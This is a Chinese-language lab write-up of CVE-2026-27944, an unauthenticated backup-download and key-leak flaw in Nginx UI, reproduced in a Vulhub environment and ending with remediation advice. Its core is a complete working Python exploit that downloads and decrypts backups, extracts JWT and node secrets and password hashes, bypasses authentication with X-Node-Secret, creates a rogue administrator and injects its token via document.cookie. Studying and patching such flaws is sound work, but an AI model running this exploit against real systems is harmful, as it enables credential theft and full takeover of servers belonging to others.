---
title: Nginx-UI
published: 2026-11-23T15:00:00+08:00
description: 全面解析 Nginx UI 未授权备份下载与加密密钥泄露漏洞（CVE-2026-27944）。涵盖 /api/backup 接口认证缺失、X-Backup-Security 响应头泄露 AES 密钥与 IV、备份解密提取集群节点密钥，以及利用 X-Node-Secret 绕过 JWT 认证接管后台的完整利用链。
image: images/Pasted image 20261123143425.png
tags:
  - Vulhub
  - CVE
category: Vulhub靶场
draft: false
pinned: false
lang: zh-CN
author: Ynm
comment: true
---

| 项目          | 详情                                          |
| ----------- | ------------------------------------------- |
| **攻击机**     | Kali Linux（IP：192.168.197.128）              |
| **靶机**      | Ubuntu Server 24.04（IP：192.168.197.88）      |
| **CVSS 评分** | CVE-2026-27944: 9.8（严重）                     |
| **典型漏洞编号**  | CVE-2026-27944 / GHSA-g9w5-qffc-6762        |
| **影响组件**    | Nginx UI < 2.3.3                            |
| **漏洞类型**    | 未授权访问 / 敏感信息泄露 / 认证绕过                       |
| **利用条件**    | Nginx UI 管理界面可达（默认 9000 端口）+ 受影响版本即可，无需任何凭证 |
| **核心原理**    | 备份接口漏挂认证中间件、加密密钥与密文同源泄露、节点密钥可绕过 JWT 认证      |

## 一、漏洞原理

Nginx UI 是一款开源的 Nginx Web 管理界面，提供在线配置编辑、SSL 证书管理、服务器监控、集群节点管理等功能。CVE-2026-27944 是其 2.3.3 之前版本中的一个严重漏洞，本质是 **“认证缺失”与“密钥与密文同源泄露”** 两个设计缺陷的叠加 ，最终可将一次未授权的信息泄露升级为对整个实例的完全接管。本次复现涵盖以下几个环节：

1.  **备份接口未授权访问**：/api/backup 接口在注册路由时未使用认证中间件（而 /api/backup/restore 接口则需要认证），允许未授权的攻击者触发完整的系统备份并下载备份文件（备份文件中的内容包括应用密钥(`app.ini`)+业务数据库(`database.db`)+所有证书私钥+所有Nginx配置）。
2.  **加密密钥随响应头泄露**：备份内容使用 **AES-256-CBC** 加密打包为 ZIP，但服务端把本次使用的密钥与 IV 以 Base64(Key)：Base64(IV) 的形式直接写入响应头 `X-Backup-Security`。密钥与密文在同一个响应中一起下发，所谓“加密”形同虚设。
3.  **备份中的凭证横向扩散**：解密后的备份包含 `app.ini`（JWT 签名密钥、集群节点密钥 Node Secret）、`database.db`（管理员密码哈希与会话）、SSL 私钥与 Nginx 配置。其中**集群节点密钥**可被请求头 `X-Node-Secret` 用来绕过 JWT 认证，直接调用管理 API。这使得攻击者能够使用该管理 API创建新的管理员用户、获取 JWT 令牌，从而完全控制 Nginx UI 实例，实现权限接管。


**完整利用链：**

```text wrap
未授权 GET /api/backup
   -> 下载加密备份 + 从X-Backup-Security提取AES Key/IV
   -> 解密备份，读取app.ini/database.db
   -> 提取Node Secret（及JWT密钥、凭证）
   -> 用X-Node-Secret绕过JWT认证访问管理API
   -> 使用管理API创建管理员/获取JWT令牌 
   -> 使用JWT令牌登录刚才创建的管理员
   -> 完全接管
```

---
## 二、漏洞复现

### 1. 环境搭建与漏洞探测

**启动靶场：**

```text wrap
docker-compose up -d
```

服务启动后监听 `9000` 端口，访问 `http://192.168.197.88:9000/` 即可看到 Nginx UI 登录页面。环境已预配置管理员账户（用户名 `admin`，密码 `admin`），无需手动初始化。
![](images/Pasted%20image%2020261123150230.png)
**探测备份接口是否可以未授权访问：**

在未认证的前提下（就是没有JWT令牌）直接请求备份接口，观察是否返回备份文件与 `X-Backup-Security` 响应头：

```text wrap
curl -i http://192.168.197.88:9000/api/backup
```

若响应中出现 `Content-Disposition: attachment; filename=backup-*.zip` 与 `X-Backup-Security` 头，且状态码为 `200`，则说明目标存在未授权备份漏洞。
![](images/Pasted%20image%2020261123153033.png)
### 2. 复现步骤

**① 下载加密备份并提取密钥**

使用目录下的 `poc.py` 脚本可自动化完成整条利用链（下面的已翻译成中文）：

```python wrap
#!/usr/bin/env python3
import argparse
import base64
import configparser
import hashlib
import io
import json
import os
import secrets
import sqlite3
import string
import struct
import sys
import tempfile
import time
import urllib.request
import zipfile
from pathlib import Path
try:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
    from cryptography.hazmat.primitives import serialization
except ImportError:
    print("请先安装依赖：pip install cryptography")
    sys.exit(1)


def aes_cbc_decrypt(data: bytes, key: bytes, iv: bytes) -> bytes:
    """AES-256-CBC 解密，并去掉 PKCS7 填充。"""
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
    decryptor = cipher.decryptor()
    decrypted = decryptor.update(data) + decryptor.finalize()
    pad_len = decrypted[-1]
    return decrypted[:-pad_len]


def download_backup(target: str) -> tuple[bytes, str]:
    """下载备份，返回 (zip 二进制数据, X-Backup-Security 响应头)。"""
    url = f"{target}/api/backup"
    print(f"[*] 正在请求备份：{url}")
    req = urllib.request.Request(url)
    resp = urllib.request.urlopen(req, timeout=15)
    security = resp.headers.get("X-Backup-Security", "")
    data = resp.read()
    print(f"[+] 已下载备份：{len(data)} 字节")
    print(f"[+] X-Backup-Security：{security}")
    return data, security


def parse_security_header(header: str) -> tuple[bytes, bytes]:
    """把 X-Backup-Security 头解析为 (key, iv) 字节串。"""
    key_b64, iv_b64 = header.split(":")
    key = base64.b64decode(key_b64)
    iv = base64.b64decode(iv_b64)
    print(f"[+] AES 密钥（{len(key)*8} 位）：{key.hex()}")
    print(f"[+] AES IV （{len(iv)*8} 位）：{iv.hex()}")
    return key, iv


def decrypt_backup(zip_data: bytes, key: bytes, iv: bytes) -> dict[str, bytes]:
    """解密备份 ZIP 内的所有文件，返回 {文件名: 明文内容}。"""
    result = {}
    with zipfile.ZipFile(io.BytesIO(zip_data)) as zf:
        for name in zf.namelist():
            encrypted = zf.read(name)
            try:
                decrypted = aes_cbc_decrypt(encrypted, key, iv)
                result[name] = decrypted
                print(f"[+] 已解密：{name}（{len(decrypted)} 字节）")
            except Exception as e:
                print(f"[-] 解密 {name} 失败：{e}")
    return result


def extract_secrets(decrypted_files: dict[str, bytes], output_dir: str) -> dict:
    """从解密出的 nginx-ui.zip 中提取敏感信息（app.ini 密钥、数据库账号等）。"""
    secrets = {}
    if "nginx-ui.zip" not in decrypted_files:
        print("[-] 备份中未找到 nginx-ui.zip")
        return secrets
    with zipfile.ZipFile(io.BytesIO(decrypted_files["nginx-ui.zip"])) as zf:
        if "app.ini" in zf.namelist():
            ini_data = zf.read("app.ini").decode()
            ini_path = os.path.join(output_dir, "app.ini")
            Path(ini_path).write_text(ini_data)
            config = configparser.ConfigParser()
            config.read_string(ini_data)
            secrets["jwt_secret"] = config.get("app", "JwtSecret", fallback="")
            secrets["node_secret"] = config.get("node", "Secret", fallback="")
            secrets["crypto_secret"] = config.get("crypto", "Secret", fallback="")
            print(f"\n[+] === 从 app.ini 提取到的密钥 ===")
            print(f"    JwtSecret：    {secrets['jwt_secret']}")
            print(f"    Node Secret：  {secrets['node_secret']}")
            print(f"    Crypto Secret：{secrets['crypto_secret']}")
        if "database.db" in zf.namelist():
            db_data = zf.read("database.db")
            db_path = os.path.join(output_dir, "database.db")
            Path(db_path).write_bytes(db_data)
            conn = sqlite3.connect(db_path)
            cursor = conn.cursor()
            print(f"\n[+] === 数据库中的用户 ===")
            try:
                for row in cursor.execute("SELECT id, name, password FROM users"):
                    print(f"    ID={row[0]}  用户名={row[1]}  密码哈希={row[2]}")
                    secrets.setdefault("users", []).append({
                        "id": row[0], "name": row[1], "password_hash": row[2]
                    })
            except sqlite3.OperationalError:
                print("    （未找到 users 表）")
            print(f"\n[+] === 活跃认证令牌 ===")
            try:
                tokens = list(cursor.execute(
                    "SELECT user_id, token, short_token, expired_at FROM auth_tokens"
                ))
                if tokens:
                    for row in tokens:
                        print(f"    用户ID={row[0]}  Token={row[1][:40]}...  过期时间={row[3]}")
                        secrets.setdefault("tokens", []).append({
                            "user_id": row[0], "token": row[1],
                            "short_token": row[2], "expired_at": row[3]
                        })
                else:
                    print("    （无活跃令牌）")
            except sqlite3.OperationalError:
                print("    （未找到 auth_tokens 表）")
            conn.close()
    return secrets


def exploit_node_secret(target: str, node_secret: str):
    """用 X-Node-Secret 请求头绕过 JWT 认证，访问管理 API。"""
    print(f"\n[*] === 使用 X-Node-Secret 进行利用 ===")
    url = f"{target}/api/users"
    req = urllib.request.Request(url, headers={"X-Node-Secret": node_secret})
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        data = json.loads(resp.read())
        print(f"[+] 管理 API 访问成功！")
        print(f"[+] {url} 的响应：")
        print(json.dumps(data, indent=2))
        return True
    except urllib.error.HTTPError as e:
        print(f"[-] 失败：HTTP {e.code} - {e.read().decode()}")
        return False


def obtain_admin_token(target: str, node_secret: str, username: str = "hacker") -> str:
    """先用 X-Node-Secret 新建管理员用户，再登录换取 JWT token（供浏览器进后台）。"""
    print(f"\n[*] === 获取管理员 JWT Token ===")
    password = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(16))

    # 第 1 步：借助节点密钥创建一个新管理员用户
    print(f"[*] 正在通过 X-Node-Secret 创建管理员用户 '{username}'...")
    body = json.dumps({"name": username, "password": password}).encode()
    req = urllib.request.Request(
        f"{target}/api/users", data=body, method="POST",
        headers={"Content-Type": "application/json", "X-Node-Secret": node_secret},
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        user_data = json.loads(resp.read())
        print(f"[+] 用户 '{username}' 创建成功（ID={user_data['id']}），密码：{password}")
    except urllib.error.HTTPError as e:
        print(f"[-] 创建用户失败：HTTP {e.code} - {e.read().decode()}")
        return ""

    # 第 2 步：获取 RSA 公钥，登录时对凭据加密传输
    print(f"[*] 正在获取 RSA 公钥...")
    body = json.dumps({
        "timestamp": int(time.time()),
        "fingerprint": hashlib.sha256(b"poc").hexdigest(),
    }).encode()
    req = urllib.request.Request(
        f"{target}/api/crypto/public_key", data=body,
        headers={"Content-Type": "application/json"},
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        result = json.loads(resp.read())
        pub_key = serialization.load_pem_public_key(result["public_key"].encode())
        nonce = result.get("nonce", "")
    except Exception as e:
        print(f"[-] 获取公钥失败：{e}")
        return ""

    # 第 3 步：用 RSA 公钥加密登录参数，调用 /api/login 换取 JWT
    print(f"[*] 正在以 '{username}' 身份登录...")
    params = json.dumps({"name": username, "password": password, "nonce": nonce}).encode()
    encrypted = pub_key.encrypt(params, asym_padding.PKCS1v15())
    body = json.dumps({"encrypted_params": base64.b64encode(encrypted).decode()}).encode()
    req = urllib.request.Request(
        f"{target}/api/login", data=body,
        headers={"Content-Type": "application/json"},
    )
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        data = json.loads(resp.read())
        token = data["token"]
        print(f"[+] 登录成功！已获取 JWT token。")
        return token
    except urllib.error.HTTPError as e:
        print(f"[-] 登录失败：HTTP {e.code} - {e.read().decode()}")
        return ""


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-27944 - Nginx UI 未授权备份利用脚本"
    )
    parser.add_argument("-u", "--url", required=True,
                        help="目标地址（例如 http://localhost:9000）")
    parser.add_argument("-o", "--output", default=None,
                        help="解密文件的输出目录（默认：临时目录）")
    parser.add_argument("--create-user", metavar="USERNAME", default=None,
                        help="新建管理员用户，并获取可用于浏览器登录后台的 JWT token")
    args = parser.parse_args()

    target = args.url.rstrip("/")
    output_dir = args.output or tempfile.mkdtemp(prefix="nginx-ui-backup-")
    os.makedirs(output_dir, exist_ok=True)
    print(f"[*] 目标：{target}")
    print(f"[*] 输出目录：{output_dir}\n")

    # 第 1 步：下载加密备份，并抓取 X-Backup-Security 响应头
    zip_data, security_header = download_backup(target)
    if not security_header:
        print("[-] 未发现 X-Backup-Security 响应头，目标可能已打补丁。")
        sys.exit(1)
    backup_path = os.path.join(output_dir, "backup.zip")
    Path(backup_path).write_bytes(zip_data)

    # 第 2 步：从响应头解析出 AES 密钥与 IV
    key, iv = parse_security_header(security_header)

    # 第 3 步：解密备份内的所有文件
    decrypted_files = decrypt_backup(zip_data, key, iv)

    # 第 4 步：从 nginx-ui.zip 中提取 app.ini 密钥与数据库账号
    secrets = extract_secrets(decrypted_files, output_dir)

    # 第 5 步：用 Node Secret 绕过 JWT 认证访问管理 API
    node_secret = secrets.get("node_secret", "")
    if node_secret:
        exploit_node_secret(target, node_secret)
    else:
        print("\n[-] 未找到 Node Secret，无法继续后续利用")

    # 第 6 步（可选）：新建管理员用户并换取 JWT token，供浏览器进入后台
    token = ""
    if node_secret and args.create_user:
        token = obtain_admin_token(target, node_secret, args.create_user)

    # 汇总输出
    print(f"\n{'='*60}")
    print(f"[+] 利用完成！")
    print(f"[+] 解密文件已保存至：{output_dir}")
    if node_secret:
        print(f"[+] 手动访问管理 API：curl -H 'X-Node-Secret: {node_secret}' {target}/api/users")
    if token:
        print(f"[+] JWT Token：{token}")
        print(f"[+] 浏览器访问：在 F12 控制台粘贴以下命令：")
        print(f'    document.cookie="token={token};path=/"')
        print(f"    然后刷新页面即可进入管理后台。")


if __name__ == "__main__":
    main()
```

执行该poc脚本：

```text wrap
python3 poc.py -u http://192.168.197.88:9000 --create-user hacker
```
![](images/Pasted%20image%2020261123151330.png)

**② 注入令牌接管后台**

脚本结束后会输出一条 `document.cookie` 命令，将其粘贴到浏览器开发者工具控制台（F12）执行即可注入 JWT 令牌。刷新页面后即可进入 Nginx UI 管理后台，在用户管理页面中可以看到新创建的 `hacker` 用户与原有的 `admin` 用户。

当然也可以用下面的方法，在浏览器的应用->Cookie中手动粘贴添加JWT令牌：
```text wrap
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJuYW1lIjoiaGFja2VyIiwidXNlcl9pZCI6MiwiaXNzIjoiTmdpbnggVUkiLCJzdWIiOiJoYWNrZXIiLCJleHAiOjE3OTU1MDQzNjIsIm5iZiI6MTc5NTQxNzk2MiwiaWF0IjoxNzk1NDE3OTYyLCJqdGkiOiIyIn0.jG4c7LU9JK3hzI5n0E8NUQh16B-nWt0Qk9ZyyJTVVug
```
![](images/Pasted%20image%2020261123152310.png)

可见已成功获得管理员权限，后续可进一步读取/篡改 Nginx 配置、下发恶意站点或植入后门，这里不再演示。

---
## 三、漏洞原理总结

| 漏洞环节                | 核心成因                               | 利用特征                          |
| :------------------ | :--------------------------------- | :---------------------------- |
| **备份接口未授权**         | `/api/backup` 漏挂认证中间件               | 未认证 `GET /api/backup` 直接下载备份  |
| **加密密钥泄露**          | Key/IV 随 `X-Backup-Security` 头下发    | `Base64(Key):Base64(IV)` 直接解密 |
| **凭证横向扩散**          | 备份含 Node Secret、JWT 密钥、密码哈希         | 解密 `app.ini` / `database.db`  |
| **认证绕过**            | `X-Node-Secret` 可绕过 JWT             | 携带节点密钥调用管理 API                |

**核心本质**：CVE-2026-27944 是**认证边界不完整**（导出接口漏挂中间件，而恢复接口有认证）与**加密设计错误**（密钥与密文同源下发）叠加引发的逻辑漏洞。当“下载权”与“解密权”落在同一攻击者手上时，加密就失去了意义；再叠加节点密钥可绕过 JWT 的机制，一次信息泄露便直接升级为整个实例的权限接管。在实战中，看到暴露在公网的管理界面（尤其备份/导出类接口），就应重点测试未授权访问与“密钥是否随响应下发”。

---
## 四、修复方案

1.  **及时升级版本**：将 Nginx UI 升级至 **2.3.3 或更高版本**，官方已在该版本修复 `/api/backup` 的未授权访问问题。
2.  **补全认证边界**：对导出、恢复、下载等所有敏感接口统一挂载认证中间件/网关，避免“一半防护”的漏挂疏漏；同类接口应有统一的鉴权基线。
3.  **正确设计备份加密**：若备份确需加密，密钥必须独立于传输通道保管，绝不能与密文在同一响应头中下发；可采用服务端主密钥托管或让用户单独设置口令。
4.  **收敛暴露面与轮换凭据**：管理界面不应暴露公网，应经内网/VPN/安全隧道访问，并配合 IP 白名单、MFA；一旦怀疑曾被利用，应将 SSL 私钥、用户凭证、会话令牌、JWT 签名密钥与节点密钥全部视为已泄露并轮换，同时审查访问日志中针对 `/api/backup` 的未授权请求及历史流量中的 `X-Backup-Security` 头。